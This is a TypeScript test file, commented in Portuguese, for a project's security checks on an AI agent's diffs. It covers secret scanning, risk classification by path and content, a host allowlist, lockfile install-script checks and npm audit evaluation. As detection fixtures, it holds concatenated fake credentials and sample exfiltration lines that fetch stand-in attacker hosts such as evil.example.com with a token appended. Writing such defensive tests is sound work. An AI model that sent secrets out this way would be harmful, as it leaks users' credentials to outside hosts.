import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, it } from 'node:test';
import { readChanges, resolveBase } from './diff-source.ts';
import { expect } from './expect.mjs';
import {
  type AuditReport,
  allowedHost,
  checkLockfile,
  classifyRisk,
  evaluateAudit,
  GUARDS,
  inGuards,
  inPerimeter,
  isAuditReport,
  isManifest,
  literalHosts,
  PERIMETER,
  parseDiff,
  scanSecrets,
  verdict,
} from './security.ts';

// Validações de segurança de toda execução (#139): a parte pura de `agent:risk` e `agent:checks`.
// Credenciais de mentira montadas por concatenação: este arquivo não pode casar com o próprio
// scanner (o diff dele passa por `agent:checks`).
const FAKE = {
  github: `gh${'p'}_${'A1b2'.repeat(10)}`,
  pat: `github_${'pat'}_${'x'.repeat(60)}`,
  anthropic: `sk-${'ant'}-${'k'.repeat(30)}`,
  aws: `AKI${'A'}${'B'.repeat(16)}`,
  pem: `-----BEGIN ${'RSA'} PRIVATE KEY-----`,
  bearer: `Bea${'rer'} ${'z'.repeat(40)}`,
  assigned: `api${'_key'} = "${'q'.repeat(30)}42"`,
};

/** Os nomes que este projeto usa de verdade: sem aspas (.env), dentro do nome, camelCase. */
const PROJECT_STYLE = [
  `GITHUB_${'TOKEN'} = "${'Q'.repeat(30)}9a"`,
  `CF_ANALYTICS_${'TOKEN'}=${'W'.repeat(38)}7`,
  `const fire${'Token'} = '${'e'.repeat(30)}55'`,
  `X_gh${'p'}_${'A1b2'.repeat(10)}`,
  `const t = 'npm_${'N'.repeat(36)}'`,
  `ey${'J'}${'a'.repeat(12)}.ey${'J'}${'b'.repeat(12)}.${'c'.repeat(12)}`,
];

function diffOf(path: string, lines: string[]): string {
  return [
    `diff --git a/${path} b/${path}`,
    `--- a/${path}`,
    `+++ b/${path}`,
    `@@ -10,2 +10,${lines.length + 1} @@`,
    ' contexto',
    ...lines.map((line) => `+${line}`),
  ].join('\n');
}

describe('parseDiff', () => {
  it('lê arquivo, linhas acrescentadas e o número de cada uma no arquivo novo', () => {
    const diff = `${diffOf('src/a.ts', ['um', 'dois'])}\n${[
      'diff --git a/x b/x',
      '--- a/x',
      '+++ /dev/null',
      '@@ -1 +0,0 @@',
      '-apagado',
    ].join('\n')}`;
    expect(parseDiff(diff)).toEqual([
      {
        path: 'src/a.ts',
        lines: [
          { line: 11, text: 'um' },
          { line: 12, text: 'dois' },
        ],
      },
    ]);
  });
});

describe('scanSecrets', () => {
  it('acha cada tipo de credencial nas linhas acrescentadas', () => {
    const findings = scanSecrets(diffOf('apps/admin/functions/x.ts', Object.values(FAKE)));
    expect(findings.map((f) => f.type)).toEqual([
      'token do GitHub',
      'PAT fine-grained do GitHub',
      'chave da Anthropic',
      'chave de acesso da AWS',
      'chave privada',
      'Bearer literal',
      'credencial atribuída',
    ]);
    expect(findings[0]).toEqual({
      file: 'apps/admin/functions/x.ts',
      line: 11,
      type: 'token do GitHub',
    });
  });

  it('nunca devolve o valor: só arquivo, linha e tipo', () => {
    const findings = scanSecrets(diffOf('a.ts', Object.values(FAKE)));
    const printed = JSON.stringify(findings);
    for (const value of Object.values(FAKE)) {
      expect(printed).not.toContain(value);
    }
    // Nem um pedaço reconhecível (o miolo de cada valor de mentira).
    for (const piece of [
      'A1b2A1b2',
      'xxxxxxxxxx',
      'kkkkkkkkkk',
      'BBBBBBBB',
      'zzzzzzzzzz',
      'qqqqqqqq',
    ]) {
      expect(printed).not.toContain(piece);
    }
    for (const finding of findings) {
      expect(Object.keys(finding).sort()).toEqual(['file', 'line', 'type']);
    }
  });

  it('acha os formatos que este projeto usa (sem aspas, no meio do nome, camelCase, JWT, npm)', () => {
    const findings = scanSecrets(diffOf('x.ts', PROJECT_STYLE));
    expect(findings.map((f) => f.line).sort((a, b) => a - b)).toEqual([11, 12, 13, 14, 15, 16]);
    const printed = JSON.stringify(findings);
    for (const value of PROJECT_STYLE) {
      expect(printed).not.toContain(value.slice(-20));
    }
  });

  it('não acusa leitura do ambiente nem nome de variável', () => {
    expect(
      scanSecrets(
        diffOf('x.ts', [
          'const token = process.env.GITHUB_TOKEN_CLOCK_PREFIXED_NAME;',
          'secret: env.CF_ANALYTICS_TOKEN,',
        ])
      )
    ).toEqual([]);
  });

  it('linha acrescentada com o texto "++ /dev/null" não cega a varredura', () => {
    const diff = diffOf('README.md', ['++ /dev/null', FAKE.github]);
    expect(scanSecrets(diff)).toEqual([{ file: 'README.md', line: 12, type: 'token do GitHub' }]);
  });

  it('não acusa o código que monta o cabeçalho nem linhas removidas', () => {
    const diff = [
      diffOf('apps/admin/functions/api/x.ts', [
        // biome-ignore lint/suspicious/noTemplateCurlyInString: o texto literal do código revisado.
        'authorization: `Bearer ${token}`,',
        "const name = 'GITHUB_TOKEN';",
      ]),
      `diff --git a/b.ts b/b.ts\n--- a/b.ts\n+++ b/b.ts\n@@ -1 +1 @@\n-${FAKE.github}\n+ok`,
    ].join('\n');
    expect(scanSecrets(diff)).toEqual([]);
  });
});

describe('classifyRisk', () => {
  const risk = (path: string, added: string[] = []) => classifyRisk([{ path, added }]);

  it('baixo: só documentação fora das listas; review rápido', () => {
    expect(risk('README.md')).toMatchObject({ level: 'baixo', review: 'rápido' });
    expect(risk('docs/history/x.md').level).toBe('baixo');
    // O CONTEXT.md é lido pelo agente: guarda.
    expect(risk('CONTEXT.md').level).toBe('alto');
  });

  it('médio: código, testes (rodam no CI) e configuração fora das listas; review padrão', () => {
    expect(risk('scripts/tools/x.ts')).toMatchObject({ level: 'médio', review: 'padrão' });
    for (const path of [
      'scripts/dev-all.mjs',
      'scripts/tools/x.test.ts',
      '.editorconfig',
      'x.ts',
    ]) {
      expect(risk(path).level, path).toBe('médio');
    }
  });

  it('alto: apagar do perímetro ou das guardas, link simbólico', () => {
    expect(
      classifyRisk([{ path: 'apps/admin/tests/auth.spec.ts', status: 'D', added: [] }]).reasons
    ).toEqual([
      { path: 'apps/admin/tests/auth.spec.ts', level: 'alto', why: 'perímetro (apagado)' },
    ]);
    expect(classifyRisk([{ path: '.githooks/pre-push', status: 'D', added: [] }]).level).toBe(
      'alto'
    );
    expect(classifyRisk([{ path: 'docs/link.md', status: 'L', added: [] }]).level).toBe('alto');
  });

  it('teste que manda dado para fora é alto; host reservado de teste não', () => {
    const exfil = ["await fetch('https://evil.example.com/x?' + token)"];
    expect(risk('scripts/tools/exfil.test.ts', exfil).level).toBe('alto');
    expect(risk('scripts/tools/x.test.ts', ["const url = 'https://fire.invalid/a';"]).level).toBe(
      'médio'
    );
    expect(risk('scripts/tools/x.ts', ['console.log(env)']).level).toBe('alto');
  });

  it('alto: perímetro, regras e guardas; review completo', () => {
    for (const path of [
      'apps/admin/functions/_middleware.ts',
      'apps/web/src/pages/index.astro',
      'apps/web/wrangler.jsonc',
      'packages/catalog/scripts/prune.ts',
      '.github/workflows/ci.yml',
      'package-lock.json',
      '.claude/commands/work-next-issue.md',
      'scripts/agent/security.ts',
      'tsconfig.web.json',
      'docs/security/threat-model.md',
    ]) {
      expect(risk(path), path).toMatchObject({ level: 'alto', review: 'completo' });
    }
  });

  it('alto pelo conteúdo: HTML/eval, CSP afrouxada, escrita, segredo, host fora da allowlist', () => {
    for (const line of [
      'el.innerHTML = x',
      'const f = new Function("x")',
      "'script-src': \"'unsafe-inline'\"",
      "await fetch(url, { method: 'POST' })",
      'env.GITHUB_TRIAGE_TOKEN',
      "fetch('https://evil.com/x')",
    ]) {
      expect(risk('scripts/tools/x.ts', [line]).level, line).toBe('alto');
    }
    expect(risk('scripts/tools/x.ts', ["fetch('https://api.github.com/x')"]).level).toBe('médio');
  });

  it('o nível é o pior entre os arquivos; lockfile entra nas checagens se o package mudou', () => {
    const result = classifyRisk([
      { path: 'README.md', added: [] },
      { path: 'package.json', added: [] },
    ]);
    expect(result.level).toBe('alto');
    expect(result.checks).toContain('lockfile');
    expect(classifyRisk([{ path: 'README.md', added: [] }]).checks).not.toContain('lockfile');
    // Diff vazio é base errada, nunca "nada a revisar" (#175).
    expect(classifyRisk([])).toMatchObject({ level: 'alto', review: 'completo' });
  });

  it('segredos e npm audit são obrigatórios em todo nível', () => {
    for (const path of [
      'README.md',
      'apps/web/scripts/x.ts',
      'apps/admin/functions/_middleware.ts',
    ]) {
      expect(risk(path).checks).toContain('segredos');
      expect(risk(path).checks).toContain('npm audit');
    }
  });

  it('perímetro e guardas: pasta, arquivo e curinga', () => {
    expect(inPerimeter('apps/admin/functions/qualquer/coisa.ts')).toBe(true);
    expect(inPerimeter('apps/admin/functionsx.ts')).toBe(false);
    expect(inGuards('tsconfig.node.json')).toBe(true);
    expect(inGuards('tsconfig/x.json')).toBe(false);
    expect(PERIMETER.length + GUARDS.length).toBeGreaterThan(30);
  });

  it('todo arquivo rastreado do repositório está classificado (#209)', () => {
    // Fora da produção e das guardas, com o motivo. O resto chega ao site, ao admin, ao R2 ou às
    // regras do agente e entra no perímetro ou nas guardas: um arquivo ou diretório novo sem
    // classificação (um `workers/` na raiz, um pacote novo) faz este teste falhar.
    const NOT_PRODUCTION = new Map([
      ['README.md', 'documentação'],
      ['PROJECT_HUB.md', 'índice de documentação'],
      ['doc/performance/HOME-PERF.md', 'documentação de desempenho'],
      ['docs/specs/', 'especificações históricas'],
      ['docs/history/', 'histórico'],
      ['docs/performance/', 'medições'],
      ['docs/placeholders-credits.md', 'créditos'],
      ['.env.example', 'exemplo de env, sem segredo; não é lido pelo build'],
      ['scripts/dev-all.test.mjs', 'teste do `dev:all` local'],
      ['apps/web/README.md', 'documentação'],
      ['apps/admin/README.md', 'documentação'],
      // Arquivos exatos: um `tasks.json` novo com `runOn: folderOpen` precisa de classificação.
      ['apps/web/.vscode/extensions.json', 'configuração do editor, sem tarefa automática'],
      ['apps/web/.vscode/launch.json', 'configuração do editor, sem tarefa automática'],
      ['apps/web/.vscode/settings.json', 'configuração do editor, sem tarefa automática'],
      ['apps/web/.vscode/tasks.json', 'configuração do editor, sem tarefa automática'],
      ['apps/admin/.env.example', 'exemplo de env, sem segredo'],
    ]);
    const exempt = (path: string) =>
      [...NOT_PRODUCTION.keys()].some((entry) =>
        entry.endsWith('/') ? path.startsWith(entry) : path === entry
      );
    const root = join(import.meta.dirname, '..', '..');
    const tracked = execFileSync('git', ['ls-files'], { cwd: root, encoding: 'utf8' })
      .split('\n')
      .filter(Boolean);
    expect(tracked.length).toBeGreaterThan(200);
    const unclassified = tracked.filter(
      (path) => !inPerimeter(path) && !inGuards(path) && !exempt(path)
    );
    expect(unclassified).toEqual([]);
    // Os caminhos novos dão risco alto (o aceite da #209).
    for (const path of [
      'apps/web/scripts/assert-production-dist.mjs',
      'apps/web/public/_headers',
      'apps/admin/scripts/sync-brand-assets.mjs',
      'packages/styles/_variables.scss',
      'packages/catalog/db/db.json',
      'apps/web/.storybook/main.ts',
    ]) {
      expect(risk(path).level, path).toBe('alto');
    }
  });
});

describe('literalHosts', () => {
  it('pula a credencial embutida na URL e devolve o host de verdade', () => {
    const embedded = `https://${'abcdef0123456789'.repeat(2)}zz@github.com/a/b`;
    expect(literalHosts(embedded)).toEqual(['github.com']);
    expect(literalHosts('https://user:pass@evil.com/x')).toEqual(['evil.com']);
  });

  it('allowlist mais os nomes reservados de teste', () => {
    expect(
      ['api.github.com', 'fire.invalid', 'evil.example', 'x.test', 'example.com'].every(allowedHost)
    ).toBe(true);
    expect(['evil.com', 'github.com.evil.com', 'examplex.com'].some(allowedHost)).toBe(false);
  });
});

describe('readChanges (git de verdade)', () => {
  it('vê apagado, rename, acento, binário e link não rastreado; nunca lê o link', () => {
    const dir = mkdtempSync(join(tmpdir(), 'trama-risk-'));
    const run = (...args: string[]) =>
      execFileSync('git', args, {
        cwd: dir,
        encoding: 'utf8',
        stdio: ['ignore', 'pipe', 'ignore'],
      });
    try {
      run('init', '-q', '-b', 'main');
      run('config', 'user.email', 't@t');
      run('config', 'user.name', 't');
      mkdirSync(join(dir, 'src/worker'), { recursive: true });
      mkdirSync(join(dir, 'test'), { recursive: true });
      writeFileSync(join(dir, 'src/worker/auth.ts'), 'export const a = 1;\n');
      writeFileSync(join(dir, 'test/auth.test.ts'), 'it();\n');
      run('add', '.');
      run('commit', '-q', '-m', 'base');
      const base = resolveBase(['--base', 'HEAD'], dir);
      run('rm', '-q', 'test/auth.test.ts');
      run('mv', 'src/worker/auth.ts', 'docs-moved.md');
      writeFileSync(join(dir, 'src/worker/ação.ts'), 'export const b = 2;\n');
      run('add', '.');
      writeFileSync(join(dir, 'src/worker/img.bin'), Buffer.from([0, 1, 2, 0, 255]));
      symlinkSync('/etc/hostname', join(dir, 'link.md'));
      const { files } = readChanges(base, dir);
      const byPath = Object.fromEntries(files.map((f) => [f.path, f.status]));
      expect(byPath).toMatchObject({
        'test/auth.test.ts': 'D',
        'src/worker/auth.ts': 'D',
        'docs-moved.md': 'A',
        'src/worker/ação.ts': 'A',
        'src/worker/img.bin': 'A',
        'link.md': 'L',
      });
      expect(files.find((f) => f.path === 'link.md')?.added).toEqual([]);
      expect(classifyRisk(files).level).toBe('alto');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('--base recusa flag e valor que não é commit', () => {
    expect(() => resolveBase(['--base', '-R'])).toThrow(/precisa de um commit/);
    expect(() => resolveBase(['--base', 'nao-existe-este-commit'])).toThrow();
  });
});

describe('checkLockfile', () => {
  const lock = (packages: Record<string, object>) => ({ packages: { '': {}, ...packages } });

  it('lista pacotes novos e reprova script de instalação novo fora do allowScripts', () => {
    const before = lock({ 'node_modules/a': { version: '1.0.0' } });
    const after = lock({
      'node_modules/a': { version: '1.0.0' },
      'node_modules/b': { version: '2.0.0', hasInstallScript: true },
      'node_modules/@x/c': { version: '3.0.0', hasInstallScript: true },
    });
    expect(checkLockfile(before, after, { '@x/c@3.0.0': true })).toEqual({
      added: ['@x/c@3.0.0', 'b@2.0.0'],
      unapprovedScripts: ['b@2.0.0'],
    });
  });

  it('script de instalação que já estava no lockfile não reprova', () => {
    const both = lock({ 'node_modules/fsevents': { version: '2.3.3', hasInstallScript: true } });
    expect(checkLockfile(both, both, {})).toEqual({ added: [], unapprovedScripts: [] });
  });

  it('versão nova de um pacote com script conta como nova', () => {
    const before = lock({ 'node_modules/esbuild': { version: '0.1.0', hasInstallScript: true } });
    const after = lock({ 'node_modules/esbuild': { version: '0.2.0', hasInstallScript: true } });
    expect(checkLockfile(before, after, { 'esbuild@0.1.0': true }).unapprovedScripts).toEqual([
      'esbuild@0.2.0',
    ]);
  });
});

describe('evaluateAudit', () => {
  const report = (vulns: Record<string, object>): AuditReport => ({
    vulnerabilities: Object.fromEntries(
      Object.entries(vulns).map(([name, v]) => [name, { name, effects: [], ...v }])
    ) as unknown as AuditReport['vulnerabilities'],
  });

  it('falha com alta ou crítica em produção', () => {
    const prod = report({ jose: { severity: 'critical', isDirect: true } });
    expect(evaluateAudit(prod, prod).failures).toEqual(['jose (critical, produção)']);
  });

  it('dev que chega ao build (vite, wrangler) falha; só pelo miniflare vira aviso', () => {
    const full = report({
      rollup: { severity: 'high', effects: ['vite'] },
      vite: { severity: 'moderate', isDirect: true },
      esbuild: { severity: 'high', effects: ['wrangler'] },
      undici: { severity: 'high', effects: ['miniflare'] },
      miniflare: { severity: 'moderate', effects: ['wrangler'] },
      wrangler: { severity: 'moderate', isDirect: true },
      typescript: { severity: 'high', isDirect: true },
      cookie: { severity: 'moderate', effects: ['vite'] },
    });
    expect(evaluateAudit(report({}), full)).toEqual({
      failures: [
        'esbuild (high, dev do build, via wrangler)',
        'rollup (high, dev do build, via vite)',
      ],
      warnings: [
        'typescript (high, dev, via typescript)',
        'undici (high, dev, via wrangler, só pelo runtime local miniflare)',
      ],
    });
  });

  it('relatório sem o formato do npm audit de hoje não conta como limpo', () => {
    expect(isAuditReport({})).toBe(false);
    expect(isAuditReport({ advisories: {} })).toBe(false);
    expect(isAuditReport(null)).toBe(false);
    expect(
      isAuditReport({
        auditReportVersion: 2,
        metadata: { vulnerabilities: {} },
        vulnerabilities: {},
      })
    ).toBe(true);
  });

  it('sem vulnerabilidades: nada', () => {
    expect(evaluateAudit({}, {})).toEqual({ failures: [], warnings: [] });
  });
});

describe('verdict', () => {
  const clean = { secrets: [], lockfile: null, npmAudit: { failures: [], warnings: ['aviso'] } };

  it('passa sem segredo, sem script novo e sem falha no audit (aviso não reprova)', () => {
    expect(verdict(clean)).toBe(true);
  });

  it('reprova com segredo, com script de instalação não aprovado ou com falha no audit', () => {
    expect(verdict({ ...clean, secrets: [{ file: 'a', line: 1, type: 'JWT' }] })).toBe(false);
    expect(verdict({ ...clean, lockfile: { added: ['b@1'], unapprovedScripts: ['b@1'] } })).toBe(
      false
    );
    expect(verdict({ ...clean, npmAudit: { failures: ['x'], warnings: [] } })).toBe(false);
  });
});

describe('adaptação ao gabi.archive (#175)', () => {
  const risk = (path: string, added: string[] = []) => classifyRisk([{ path, added }]);

  it('perímetro: site público, admin, CLIs do catálogo e deploy', () => {
    for (const path of [
      'apps/web/src/components/Card.astro',
      'apps/admin/functions/api/media.ts',
      'apps/admin/src/pages/index.astro',
      'apps/admin/wrangler.toml',
      'apps/web/wrangler.jsonc',
      'packages/catalog/scripts/db-prune.ts',
      'apps/web/tests/home.spec.ts',
    ]) {
      expect(inPerimeter(path)).toBe(true);
    }
    // Travas de chave do R2 e leitura do banco (#175, review de segurança).
    expect(inPerimeter('packages/catalog/src/db-paths.ts')).toBe(true);
    expect(inPerimeter('packages/catalog/tests/safe-r2-key.test.ts')).toBe(true);
    expect(inPerimeter('scripts/tools/x.ts')).toBe(false);
    // A trava de deploy da #193 entrou no perímetro (#209).
    expect(inPerimeter('apps/web/scripts/x.ts')).toBe(true);
    for (const path of [
      'apps/web/tsconfig.json',
      'packages/styles/package.json',
      'docs/deploy/cloudflare-access-admin.md',
      '.gitignore',
    ]) {
      expect(inGuards(path)).toBe(true);
    }
    expect(inGuards('scripts/ci/plan.mjs')).toBe(true);
    expect(inGuards('apps/web/package.json')).toBe(true);
  });

  it('set:html do Astro, escrita ou exclusão no R2 e token da Cloudflare sobem o risco', () => {
    const code = 'scripts/tools/x.ts';
    for (const line of [
      '<div set:html={body} />',
      'await env.MEDIA.delete(key);',
      'await bucket.put(key, body);',
      'export async function prune() {}',
      'const t = env.CLOUDFLARE_API_TOKEN;',
      'if (env.CF_ACCESS_AUD) return;',
      'const off = env.REQUIRE_CF_ACCESS;',
      'await putObject(key, file);',
      'pruneOrphans(keys);',
    ]) {
      expect(risk(code, [line]).level).toBe('alto');
    }
    expect(risk(code, ['const n = items.length;']).level).toBe('médio');
  });

  it('o host público do R2 e o schema.org estão na allowlist', () => {
    expect(allowedHost('pub-6921d3c03c0a4b3ba78f8d782cb25163.r2.dev')).toBe(true);
    expect(allowedHost('schema.org')).toBe(true);
    expect(allowedHost('pub-outro.r2.dev')).toBe(false);
  });

  it('vulnerabilidade alta que chega ao astro (build do site e do admin) falha', () => {
    const report = (vulns: Record<string, object>): AuditReport => ({
      vulnerabilities: Object.fromEntries(
        Object.entries(vulns).map(([name, v]) => [name, { name, effects: [], ...v }])
      ) as unknown as AuditReport['vulnerabilities'],
    });
    const full = report({
      esbuild: { severity: 'high', effects: ['vite'] },
      vite: { severity: 'moderate', effects: ['astro'] },
      astro: { severity: 'moderate', isDirect: true },
    });
    expect(evaluateAudit(report({}), full).failures).toEqual([
      'esbuild (high, dev do build, via astro)',
    ]);
  });

  it('a chave global da Cloudflare no X-Auth-Key é segredo (só o tipo sai)', () => {
    const line = `headers['X-Auth-${'Key'}'] = '${'a1'.repeat(18)}c';`;
    const findings = scanSecrets(diffOf('apps/web/scripts/x.ts', [line]));
    expect(findings.map((f) => f.type)).toContain('chave global da Cloudflare');
    expect(JSON.stringify(findings)).not.toContain('a1a1');
  });

  it('o package.json de um workspace pede a checagem do lockfile; xpackage.json não', () => {
    expect(isManifest('apps/web/package.json')).toBe(true);
    expect(isManifest('package-lock.json')).toBe(true);
    expect(isManifest('xpackage.json')).toBe(false);
    expect(risk('apps/web/package.json').checks).toContain('lockfile');
  });

  it('os hostnames do projeto e o registro do npm estão na allowlist', () => {
    for (const host of [
      'registry.npmjs.org',
      'gabi-archive.beduinigor.workers.dev',
      'gabi-archive-admin.pages.dev',
      'www.w3.org',
    ]) {
      expect(allowedHost(host)).toBe(true);
    }
  });

  it('o fim de uma chave privada também é acusado (apagar só o BEGIN não basta)', () => {
    const end = `-----END ${'RSA'} PRIVATE KEY-----`;
    const findings = scanSecrets(
      diffOf('apps/web/scripts/k.pem', ['MIIBOgIBAAJBAKj34GkxFhD9', end])
    );
    expect(findings.map((f) => f.type)).toEqual(['fim de chave privada']);
  });
});
